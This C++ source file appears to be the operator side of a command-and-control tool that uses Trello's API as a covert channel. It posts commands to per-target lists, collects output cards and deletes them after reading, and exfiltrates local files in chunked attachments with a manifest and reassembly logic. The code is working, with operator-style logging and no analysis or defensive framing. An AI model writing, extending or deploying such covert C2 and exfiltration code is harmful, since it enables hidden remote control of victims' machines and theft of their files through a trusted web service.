#include "trello_api.h"
#include "config.h"
#include "http_utils.h"

#include <windows.h>
#include <cctype>
#include <cstring>
#include <algorithm>
#include <iostream>
#include <iomanip>
#include <sstream>
#include <vector>
#include <chrono>
#include <thread>

std::string UrlEncode(const std::string& value) {
    std::ostringstream escaped;
    escaped.fill('0');
    escaped << std::hex;
    for (char c : value) {
        if (isalnum((unsigned char)c) || c == '-' || c == '_' || c == '.' || c == '~') {
            escaped << c;
        } else if (c == ' ') {
            escaped << '+';
        } else {
            escaped << '%' << std::uppercase << std::setw(2) << int((unsigned char)c);
        }
    }
    return escaped.str();
}

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

std::string TruncateCardName(const std::string& name) {
    return name.substr(0, name.size() > 50 ? 50 : name.size());
}

bool UploadResultNameMatches(const std::string& cardName, const std::string& uploadCmd) {
    std::string name = UnescapeJson(cardName);
    if (name.rfind("upload ", 0) != 0) return false;

    std::string expected = TruncateCardName(uploadCmd);
    if (name == expected) return true;

    // Trello may store a shorter title than our local substr(0,50), especially
    // when backslashes were double-escaped before the card was created.
    if (name.size() <= expected.size())
        return expected.compare(0, name.size(), name) == 0;
    return name.compare(0, expected.size(), expected) == 0;
}

std::string CreateTrelloList(const std::string& boardId, const std::string& listName) {
    std::string escapedName = JsonEscape(listName);
    std::cout << "[*] Creating Trello list: " << escapedName << std::endl;
    std::string jsonBody = "{\"name\":\"" + escapedName + "\",\"idBoard\":\"" + boardId + "\"}";
    std::string urlPath = "/1/lists?key=" + API_KEY + "&token=" + TOKEN;
    std::cout << "[*] POSTing to: " << urlPath << std::endl;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    std::cout << "[*] Response: " << resp << std::endl;
    return JsonExtractString(resp, "id");
}

static std::string TruncateForTrelloDesc(const std::string& result) {
    if (result.size() <= TRELLO_DESC_MAX)
        return result;

    const std::string markerPrefix = "\n\n[truncated: output was ";
    const std::string markerSuffix = " chars; showing first ";
    const std::string markerEnd = "]";

    // Reserve space so escaped output + marker still fit under the hard limit.
    const size_t approxMarkerLen =
        markerPrefix.size() + 20 + markerSuffix.size() + 20 + markerEnd.size();
    size_t keep = (TRELLO_DESC_MAX > approxMarkerLen)
        ? (TRELLO_DESC_MAX - approxMarkerLen)
        : TRELLO_DESC_MAX;

    std::string truncated = result.substr(0, keep);
    truncated += markerPrefix + std::to_string(result.size())
              + markerSuffix + std::to_string(keep) + markerEnd;
    return truncated;
}

std::string PostResults(const std::string& command, const std::string& result, const std::string& listId) {
    std::string safeResult = TruncateForTrelloDesc(result);

    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(listId) +
        "\",\"name\":\"" + JsonEscape(TruncateCardName(command)) +
        "\",\"desc\":\"" + JsonEscape(safeResult) + "\"}";

    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    return HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
}

// returns the card id
std::string PostCommandToTarget(const std::string& cmdListId, const std::string& command) {
    std::string fullQuery = "?key=" + API_KEY + "&token=" + TOKEN +
                            "&idList=" + cmdListId +
                            "&name=" + UrlEncode(command);
    std::wstring wPath = std::wstring(L"/1/cards") + std::wstring(fullQuery.begin(), fullQuery.end());
    std::string resp = HttpPost(L"api.trello.com", wPath.c_str(), "");
    std::cout << "[+] Command posted.\n";
    return JsonExtractString(resp, "id");
}

void DeleteCommandCard(const std::string& cardId) {
    std::string deletePath = "/1/cards/" + cardId;
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());
}

bool FetchSingleResultForTarget(const std::string& resListId, std::string& command, std::string& output) {
    std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) return false;

    std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");
    std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    if (cardIds.empty()) return false;

    size_t count = cardIds.size();
    if (cardNames.size() < count) count = cardNames.size();
    if (cardDescs.size() < count) count = cardDescs.size();

    for (size_t i = 0; i < count; ++i) {
        std::string desc = UnescapeJson(cardDescs[i]);
        if (desc.rfind("TRELLO_FILE_MANIFEST:", 0) == 0 ||
            desc.rfind("https://", 0) == 0 ||
            desc.rfind("http://", 0) == 0) {
            continue;
        }

        command = UnescapeJson(cardNames[i]);
        output  = desc;

        std::string deletePath = "/1/cards/" + cardIds[i];
        std::wstring wDeletePath = BuildPath(deletePath);
        HttpDelete(L"api.trello.com", wDeletePath.c_str());
        return true;
    }

    return false;
}

bool FetchAllResultsForTarget(const std::string& resListId) {
    std::string cmd, out;
    bool found = false;
    while (FetchSingleResultForTarget(resListId, cmd, out)) {
        std::cout << out;
        if (!out.empty() && out.back() != '\n')
            std::cout << std::endl;
        found = true;
    }
    return found;
}

void DeleteAllCardsInList(const std::string& listId) {
    std::string listPath = "/1/lists/" + listId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    for (const auto& cardId : JsonExtractArrayStrings(cardsJson, "id")) {
        std::string deletePath = "/1/cards/" + cardId;
        HttpDelete(L"api.trello.com", BuildPath(deletePath).c_str());
    }
}

bool ArchiveList(const std::string& listId) {
    std::string putPath = "/1/lists/" + listId + "?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wPutPath(putPath.begin(), putPath.end());
    std::string resp = HttpPut(L"api.trello.com", wPutPath.c_str(), "{\"closed\":true}");
    return !resp.empty();
}

void DeleteCardByNameInList(const std::string& listId, const std::string& cardName) {
    std::string listPath = "/1/lists/" + listId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    auto ids   = JsonExtractArrayStrings(cardsJson, "id");
    auto names = JsonExtractArrayStrings(cardsJson, "name");
    for (size_t i = 0; i < names.size(); ++i) {
        if (names[i] == cardName) {
            HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + ids[i]).c_str());
            break;
        }
    }
}

std::string CreateTrelloCard(const std::string& listId, const std::string& cardName) {
    std::string escapedName = JsonEscape(TruncateCardName(cardName));
    std::string jsonBody = "{\"name\":\"" + escapedName + "\",\"idList\":\"" + listId + "\"}";
    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    return JsonExtractString(resp, "id");
}

static bool ExtractUrlFromJson(const std::string& json, std::string& outUrl) {
    std::string key = "\"url\":\"";
    size_t startPos = json.find(key);
    if (startPos == std::string::npos) return false;

    startPos += key.length();
    size_t endPos = json.find("\"", startPos);
    if (endPos == std::string::npos) return false;

    outUrl = json.substr(startPos, endPos - startPos);
    return true;
}

bool UpdateCardDesc(const std::string& cardId, const std::string& description) {
    std::string jsonBody = "{\"desc\":\"" + JsonEscape(description) + "\"}";
    std::string urlPath = "/1/cards/" + cardId + "?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPut(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    return !resp.empty();
}

static bool LooksLikeAttachmentUrl(const std::string& value) {
    return value.rfind("https://", 0) == 0 || value.rfind("http://", 0) == 0;
}

bool UploadCardAttachment(const std::string& cardId,
                          const std::string& fileName,
                          const std::vector<uint8_t>& data,
                          std::string& outAttachUrl) {
    std::string urlPath = "/1/cards/" + cardId + "/attachments?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wPath(urlPath.begin(), urlPath.end());
    std::string jsonResponse = HttpPostMultipart(
        L"api.trello.com", wPath.c_str(), "file", fileName, data);
    if (jsonResponse.empty())
        return false;

    if (!ExtractUrlFromJson(jsonResponse, outAttachUrl))
        return false;

    if (!LooksLikeAttachmentUrl(outAttachUrl))
        return false;

    if (!UpdateCardDesc(cardId, outAttachUrl))
        return false;

    return true;
}

// ------------------------------------------------------------
// Chunked file upload (from testing/test.cpp)
// ------------------------------------------------------------
static const uint64_t TRELLO_CHUNK_BYTES =
    (uint64_t)TRELLO_ATTACHMENT_MAX_BYTES - (64ull * 1024);

static std::string TrimFilePath(const std::string& path) {
    size_t first = path.find_first_not_of(" \t\n\r\"'");
    if (first == std::string::npos) return "";
    size_t last = path.find_last_not_of(" \t\n\r\"'");
    return path.substr(first, (last - first + 1));
}

static std::string FileBaseName(const std::string& path) {
    size_t pos = path.find_last_of("/\\");
    if (pos == std::string::npos) return path;
    return path.substr(pos + 1);
}

static std::string Pad3(int n) {
    char buf[16];
    snprintf(buf, sizeof(buf), "%03d", n);
    return buf;
}

static std::string MakePartFileName(const std::string& originalName, int index, int total) {
    if (total <= 1) return originalName;
    return originalName + ".part" + Pad3(index) + "of" + Pad3(total);
}

static std::string BuildManifest(const std::string& originalName, uint64_t totalBytes,
                                 uint64_t chunkBytes, int parts) {
    return std::string("TRELLO_FILE_MANIFEST:") +
           "{\"originalName\":\"" + JsonEscape(originalName) +
           "\",\"totalBytes\":" + std::to_string(totalBytes) +
           ",\"chunkBytes\":" + std::to_string(chunkBytes) +
           ",\"parts\":" + std::to_string(parts) + "}";
}

struct LocalFileInfo {
    bool ok = false;
    std::string error;
    std::string path;
    std::string fileName;
    uint64_t size = 0;
};

struct LocalFileChunk {
    bool ok = false;
    std::string error;
    std::vector<uint8_t> data;
};

static LocalFileInfo GetLocalFileInfo(const std::string& path) {
    LocalFileInfo result;
    std::string filePath = TrimFilePath(path);
    if (filePath.empty()) {
        result.error = "Empty file path.";
        return result;
    }

    DWORD attrs = GetFileAttributesA(filePath.c_str());
    if (attrs == INVALID_FILE_ATTRIBUTES) {
        result.error = "File not found. Error: " + std::to_string(GetLastError());
        return result;
    }
    if (attrs & FILE_ATTRIBUTE_DIRECTORY) {
        result.error = "Path is a directory, not a file.";
        return result;
    }

    HANDLE hFile = CreateFileA(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        result.error = "Cannot open file. Error: " + std::to_string(GetLastError());
        return result;
    }

    LARGE_INTEGER fileSize{};
    if (!GetFileSizeEx(hFile, &fileSize) || fileSize.QuadPart <= 0) {
        CloseHandle(hFile);
        result.error = "File is empty or size query failed.";
        return result;
    }
    CloseHandle(hFile);

    result.path = filePath;
    result.fileName = FileBaseName(filePath);
    result.size = (uint64_t)fileSize.QuadPart;
    result.ok = true;
    return result;
}

static LocalFileChunk ReadLocalFileChunk(const std::string& path, uint64_t offset, DWORD length) {
    LocalFileChunk result;
    if (length == 0) {
        result.error = "Requested chunk length is 0.";
        return result;
    }

    HANDLE hFile = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        result.error = "Cannot open file. Error: " + std::to_string(GetLastError());
        return result;
    }

    LARGE_INTEGER li{};
    li.QuadPart = (LONGLONG)offset;
    if (!SetFilePointerEx(hFile, li, NULL, FILE_BEGIN)) {
        CloseHandle(hFile);
        result.error = "Seek failed. Error: " + std::to_string(GetLastError());
        return result;
    }

    result.data.resize(length);
    DWORD bytesRead = 0;
    if (!ReadFile(hFile, result.data.data(), length, &bytesRead, NULL) || bytesRead != length) {
        CloseHandle(hFile);
        result.error = "Failed to read chunk. Error: " + std::to_string(GetLastError());
        result.data.clear();
        return result;
    }
    CloseHandle(hFile);

    result.ok = true;
    return result;
}

static void DeleteUploadedAttachments(const std::string& cardId,
                                      const std::vector<std::string>& attachmentIds) {
    for (const std::string& id : attachmentIds) {
        if (id.empty()) continue;
        std::string urlPath = "/1/cards/" + cardId + "/attachments/" + id;
        HttpDelete(L"api.trello.com", BuildPath(urlPath).c_str());
    }
}

bool UploadFileToTrello(const std::string& filePath,
                        const std::string& cardId,
                        std::string& outAttachUrl,
                        std::string& outErrorMessage) {
    LocalFileInfo info = GetLocalFileInfo(filePath);
    if (!info.ok) {
        outErrorMessage = "File read failed: " + info.error;
        return false;
    }

    const uint64_t chunkSize = TRELLO_CHUNK_BYTES;
    int totalParts = (int)((info.size + chunkSize - 1) / chunkSize);
    if (totalParts < 1) {
        outErrorMessage = "Invalid part count.";
        return false;
    }

    std::string urlPath = "/1/cards/" + cardId + "/attachments?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wPath(urlPath.begin(), urlPath.end());

    std::vector<std::string> uploadedIds;
    std::string firstUrl;

    for (int i = 1; i <= totalParts; ++i) {
        uint64_t offset = (uint64_t)(i - 1) * chunkSize;
        uint64_t remaining = info.size - offset;
        DWORD thisLen = (DWORD)((remaining > chunkSize) ? chunkSize : remaining);

        LocalFileChunk chunk = ReadLocalFileChunk(info.path, offset, thisLen);
        if (!chunk.ok) {
            DeleteUploadedAttachments(cardId, uploadedIds);
            outErrorMessage = "Failed to read part " + std::to_string(i) + " of " +
                              std::to_string(totalParts) + ": " + chunk.error;
            return false;
        }

        std::string partName = MakePartFileName(info.fileName, i, totalParts);
        std::string jsonResponse = HttpPostMultipart(
            L"api.trello.com", wPath.c_str(), "file", partName, chunk.data);

        if (jsonResponse.empty()) {
            DeleteUploadedAttachments(cardId, uploadedIds);
            outErrorMessage = "WinHTTP POST failed on part " + std::to_string(i) +
                              " of " + std::to_string(totalParts) + ".";
            return false;
        }

        std::string attachUrl;
        if (!ExtractUrlFromJson(jsonResponse, attachUrl)) {
            DeleteUploadedAttachments(cardId, uploadedIds);
            outErrorMessage = "Failed to parse URL from part " + std::to_string(i) +
                              " response: " + jsonResponse;
            return false;
        }
        if (firstUrl.empty()) firstUrl = attachUrl;

        std::string attachId = JsonExtractString(jsonResponse, "id");
        if (!attachId.empty())
            uploadedIds.push_back(attachId);

        if (i < totalParts)
            Sleep(150);
    }

    outAttachUrl = firstUrl;

    std::string manifest = BuildManifest(info.fileName, info.size, chunkSize, totalParts);
    if (!UpdateCardDesc(cardId, manifest)) {
        outErrorMessage = "Parts uploaded, but failed to write manifest to card description.";
        return false;
    }

    return true;
}

// ------------------------------------------------------------
// Chunked file download / reassembly (from testing/download.cpp)
// ------------------------------------------------------------
static const char* MANIFEST_MARKER = "TRELLO_FILE_MANIFEST:";

static std::wstring ToWideUtf8(const std::string& s) {
    if (s.empty()) return L"";
    int sizeNeeded = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), NULL, 0);
    std::wstring wstrTo(sizeNeeded, 0);
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), &wstrTo[0], sizeNeeded);
    return wstrTo;
}

static std::string UrlEncodePathSegment(const std::string& s) {
    std::string out;
    out.reserve(s.size());
    for (unsigned char c : s) {
        if (isalnum(c) || c == '-' || c == '_' || c == '.' || c == '~') {
            out += (char)c;
        } else {
            char buf[8];
            snprintf(buf, sizeof(buf), "%%%02X", c);
            out += buf;
        }
    }
    return out;
}

static std::wstring TrelloOAuthHeader() {
    return L"Authorization: OAuth oauth_consumer_key=\"" + ToWideUtf8(API_KEY) +
           L"\", oauth_token=\"" + ToWideUtf8(TOKEN) + L"\"\r\n";
}

struct AttachmentInfo {
    std::string id;
    std::string name;
    std::string url;
    uint64_t bytes = 0;
};

struct PartNameInfo {
    std::string original;
    int index = 0;
    int total = 0;
};

static bool ParsePartName(const std::string& name, PartNameInfo& out) {
    const std::string marker = ".part";
    size_t pos = name.rfind(marker);
    if (pos == std::string::npos || pos == 0)
        return false;
    std::string rest = name.substr(pos + marker.size());
    size_t ofPos = rest.find("of");
    if (ofPos == std::string::npos || ofPos == 0)
        return false;
    std::string idxStr = rest.substr(0, ofPos);
    std::string totStr = rest.substr(ofPos + 2);
    if (idxStr.empty() || totStr.empty())
        return false;
    for (char c : idxStr) {
        if (!isdigit((unsigned char)c)) return false;
    }
    for (char c : totStr) {
        if (!isdigit((unsigned char)c)) return false;
    }
    out.original = name.substr(0, pos);
    out.index = atoi(idxStr.c_str());
    out.total = atoi(totStr.c_str());
    return out.index > 0 && out.total > 0 && out.index <= out.total;
}

static bool ParseAttachments(const std::string& json, std::vector<AttachmentInfo>& out) {
    size_t pos = 0;
    while (true) {
        size_t objStart = json.find('{', pos);
        if (objStart == std::string::npos) break;
        size_t objEnd = json.find('}', objStart);
        if (objEnd == std::string::npos) break;
        std::string obj = json.substr(objStart, objEnd - objStart + 1);
        AttachmentInfo a;
        a.id = JsonExtractString(obj, "id");
        a.name = JsonExtractString(obj, "name");
        a.url = JsonExtractString(obj, "url");
        a.bytes = JsonExtractUint64(obj, "bytes");
        if (!a.id.empty() && !a.name.empty())
            out.push_back(a);
        pos = objEnd + 1;
    }
    return !out.empty();
}

static bool ParseManifest(const std::string& desc,
                          std::string& originalName,
                          uint64_t& totalBytes,
                          uint64_t& chunkBytes,
                          int& parts) {
    size_t p = desc.find(MANIFEST_MARKER);
    if (p == std::string::npos)
        return false;
    std::string json = desc.substr(p + strlen(MANIFEST_MARKER));
    originalName = JsonExtractString(json, "originalName");
    totalBytes = JsonExtractUint64(json, "totalBytes");
    chunkBytes = JsonExtractUint64(json, "chunkBytes");
    parts = (int)JsonExtractUint64(json, "parts");
    return !originalName.empty() && parts > 0;
}

static bool StreamResponseToHandle(HINTERNET hRequest, HANDLE hFile, uint64_t* outBytesWritten) {
    DWORD bytesRead = 0;
    uint64_t totalBytes = 0;
    char buffer[8192];
    while (WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        DWORD written = 0;
        if (!WriteFile(hFile, buffer, bytesRead, &written, NULL) || written != bytesRead)
            return false;
        totalBytes += written;
    }
    if (outBytesWritten) *outBytesWritten = totalBytes;
    return true;
}

static bool DownloadTrelloAttachment(const std::wstring& path,
                                     HANDLE hOutFile,
                                     uint64_t* outBytesWritten) {
    if (outBytesWritten) *outBytesWritten = 0;

    WinHttpHandle session = WinHttpOpen(L"TrelloAgent/1.0",
                                        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                        WINHTTP_NO_PROXY_NAME,
                                        WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return false;

    WinHttpHandle connect = WinHttpConnect(session, L"api.trello.com",
                                           INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!connect) return false;

    WinHttpHandle request = WinHttpOpenRequest(connect, L"GET", path.c_str(), NULL,
                                               WINHTTP_NO_REFERER,
                                               WINHTTP_DEFAULT_ACCEPT_TYPES,
                                               WINHTTP_FLAG_SECURE);
    if (!request) return false;

    DWORD redirectPolicy = WINHTTP_OPTION_REDIRECT_POLICY_NEVER;
    WinHttpSetOption(request, WINHTTP_OPTION_REDIRECT_POLICY, &redirectPolicy, sizeof(redirectPolicy));

    std::wstring authHeader = TrelloOAuthHeader();
    if (!WinHttpSendRequest(request, authHeader.c_str(), (DWORD)-1,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(request, NULL))
        return false;

    DWORD statusCode = 0;
    DWORD dwSize = sizeof(statusCode);
    WinHttpQueryHeaders(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &statusCode, &dwSize, WINHTTP_NO_HEADER_INDEX);

    if (statusCode == 200)
        return StreamResponseToHandle(request, hOutFile, outBytesWritten);

    if (statusCode != 302 && statusCode != 307)
        return false;

    DWORD locSize = 0;
    WinHttpQueryHeaders(request, WINHTTP_QUERY_LOCATION, WINHTTP_HEADER_NAME_BY_INDEX,
                        NULL, &locSize, WINHTTP_NO_HEADER_INDEX);
    if (locSize < sizeof(wchar_t))
        locSize = 8192 * sizeof(wchar_t);
    std::vector<wchar_t> locationBuffer(locSize / sizeof(wchar_t) + 1, 0);
    DWORD locBufBytes = (DWORD)(locationBuffer.size() * sizeof(wchar_t));
    if (!WinHttpQueryHeaders(request, WINHTTP_QUERY_LOCATION, WINHTTP_HEADER_NAME_BY_INDEX,
                             locationBuffer.data(), &locBufBytes, WINHTTP_NO_HEADER_INDEX))
        return false;

    URL_COMPONENTS urlComp{};
    urlComp.dwStructSize = sizeof(URL_COMPONENTS);
    wchar_t hostName[256] = {0};
    wchar_t urlPath[4096] = {0};
    wchar_t extraInfo[4096] = {0};
    urlComp.lpszHostName = hostName;
    urlComp.dwHostNameLength = sizeof(hostName) / sizeof(wchar_t);
    urlComp.lpszUrlPath = urlPath;
    urlComp.dwUrlPathLength = sizeof(urlPath) / sizeof(wchar_t);
    urlComp.lpszExtraInfo = extraInfo;
    urlComp.dwExtraInfoLength = sizeof(extraInfo) / sizeof(wchar_t);

    if (!WinHttpCrackUrl(locationBuffer.data(), 0, 0, &urlComp))
        return false;

    INTERNET_PORT s3Port = urlComp.nPort ? urlComp.nPort : INTERNET_DEFAULT_HTTPS_PORT;
    std::wstring s3Path = std::wstring(urlPath) + extraInfo;

    WinHttpHandle s3Connect = WinHttpConnect(session, hostName, s3Port, 0);
    if (!s3Connect) return false;

    DWORD s3Flags = (urlComp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    WinHttpHandle s3Request = WinHttpOpenRequest(s3Connect, L"GET", s3Path.c_str(), NULL,
                                                 WINHTTP_NO_REFERER,
                                                 WINHTTP_DEFAULT_ACCEPT_TYPES, s3Flags);
    if (!s3Request) return false;

    if (!WinHttpSendRequest(s3Request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(s3Request, NULL))
        return false;

    dwSize = sizeof(statusCode);
    WinHttpQueryHeaders(s3Request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &statusCode, &dwSize, WINHTTP_NO_HEADER_INDEX);
    if (statusCode != 200)
        return false;

    return StreamResponseToHandle(s3Request, hOutFile, outBytesWritten);
}

bool DownloadCardFile(const std::string& cardId,
                      const std::string& localSavePath,
                      std::string& outErrorMessage) {
    if (cardId.empty()) {
        outErrorMessage = "Card id is empty.";
        return false;
    }

    std::string attQuery = "/1/cards/" + cardId + "/attachments?fields=id,name,bytes,url";
    std::string attJson = HttpGet(L"api.trello.com", BuildPath(attQuery).c_str());
    if (attJson.empty()) {
        outErrorMessage = "Could not list attachments.";
        return false;
    }

    std::vector<AttachmentInfo> attachments;
    if (!ParseAttachments(attJson, attachments)) {
        outErrorMessage = "No attachments on card.";
        return false;
    }

    std::string descQuery = "/1/cards/" + cardId + "?fields=desc";
    std::string cardJson = HttpGet(L"api.trello.com", BuildPath(descQuery).c_str());
    std::string desc = JsonExtractString(cardJson, "desc");

    std::string manifestName;
    uint64_t manifestTotal = 0;
    uint64_t manifestChunk = 0;
    int manifestParts = 0;
    bool hasManifest = ParseManifest(desc, manifestName, manifestTotal, manifestChunk, manifestParts);

    struct PartRef {
        int index = 0;
        int total = 0;
        AttachmentInfo att;
    };
    std::vector<PartRef> parts;
    for (const auto& a : attachments) {
        PartNameInfo pn;
        if (!ParsePartName(a.name, pn))
            continue;
        if (hasManifest && pn.original != manifestName)
            continue;
        parts.push_back({pn.index, pn.total, a});
    }

    std::vector<AttachmentInfo> ordered;
    std::string originalName;

    if (parts.empty() && hasManifest && manifestParts > 1) {
        outErrorMessage = "Manifest says " + std::to_string(manifestParts) +
                          " parts but no .partNNNofMMM attachment names were found.";
        return false;
    }

    if (!parts.empty()) {
        std::sort(parts.begin(), parts.end(),
                  [](const PartRef& a, const PartRef& b) { return a.index < b.index; });
        int expectedTotal = parts[0].total;
        originalName = parts[0].att.name;
        PartNameInfo firstPn;
        if (ParsePartName(parts[0].att.name, firstPn))
            originalName = firstPn.original;

        if ((int)parts.size() != expectedTotal) {
            outErrorMessage = "Expected " + std::to_string(expectedTotal) +
                              " parts, found " + std::to_string(parts.size()) + ".";
            return false;
        }
        for (int i = 0; i < expectedTotal; ++i) {
            if (parts[i].index != i + 1 || parts[i].total != expectedTotal) {
                outErrorMessage = "Missing or mismatched part " + std::to_string(i + 1) +
                                  " of " + std::to_string(expectedTotal) + ".";
                return false;
            }
            ordered.push_back(parts[i].att);
        }
        if (hasManifest && manifestParts != expectedTotal) {
            outErrorMessage = "Manifest part count (" + std::to_string(manifestParts) +
                              ") does not match attachment names (" +
                              std::to_string(expectedTotal) + ").";
            return false;
        }
    } else {
        for (const auto& a : attachments) {
            if (a.name == "_manifest.json") continue;
            ordered.push_back(a);
            originalName = a.name;
            break;
        }
        if (ordered.empty()) {
            outErrorMessage = "No file attachment found.";
            return false;
        }
    }

    uint64_t totalWritten = 0;
    std::string tempPath = localSavePath + ".download.tmp";
    HANDLE hOutFile = CreateFileA(tempPath.c_str(), GENERIC_WRITE, FILE_SHARE_READ,
                                  NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hOutFile == INVALID_HANDLE_VALUE) {
        outErrorMessage = "Cannot create temp file. Error: " + std::to_string(GetLastError());
        return false;
    }

    bool downloadOk = true;
    for (size_t i = 0; i < ordered.size(); ++i) {
        std::string dlPath = "/1/cards/" + cardId + "/attachments/" + ordered[i].id +
                             "/download/" + UrlEncodePathSegment(ordered[i].name);
        uint64_t wrote = 0;
        std::cout << "[*] Downloading part " << (i + 1) << "/" << ordered.size()
                  << ": " << ordered[i].name << std::endl;
        if (!DownloadTrelloAttachment(ToWideUtf8(dlPath), hOutFile, &wrote)) {
            outErrorMessage = "Download failed for " + ordered[i].name;
            downloadOk = false;
            break;
        }
        totalWritten += wrote;
        if (i + 1 < ordered.size())
            Sleep(150);
    }

    CloseHandle(hOutFile);
    if (!downloadOk) {
        DeleteFileA(tempPath.c_str());
        return false;
    }

    if (hasManifest && manifestTotal > 0 && totalWritten != manifestTotal) {
        outErrorMessage = "Size mismatch: wrote " + std::to_string(totalWritten) +
                          " expected " + std::to_string(manifestTotal);
        DeleteFileA(tempPath.c_str());
        return false;
    }

    DeleteFileA(localSavePath.c_str());
    if (!MoveFileA(tempPath.c_str(), localSavePath.c_str())) {
        outErrorMessage = "MoveFileA failed. Assembled file left at: " + tempPath +
                          " Error: " + std::to_string(GetLastError());
        return false;
    }

    std::cout << "[+] Reassembled " << totalWritten << " bytes as " << originalName << std::endl;
    return true;
}
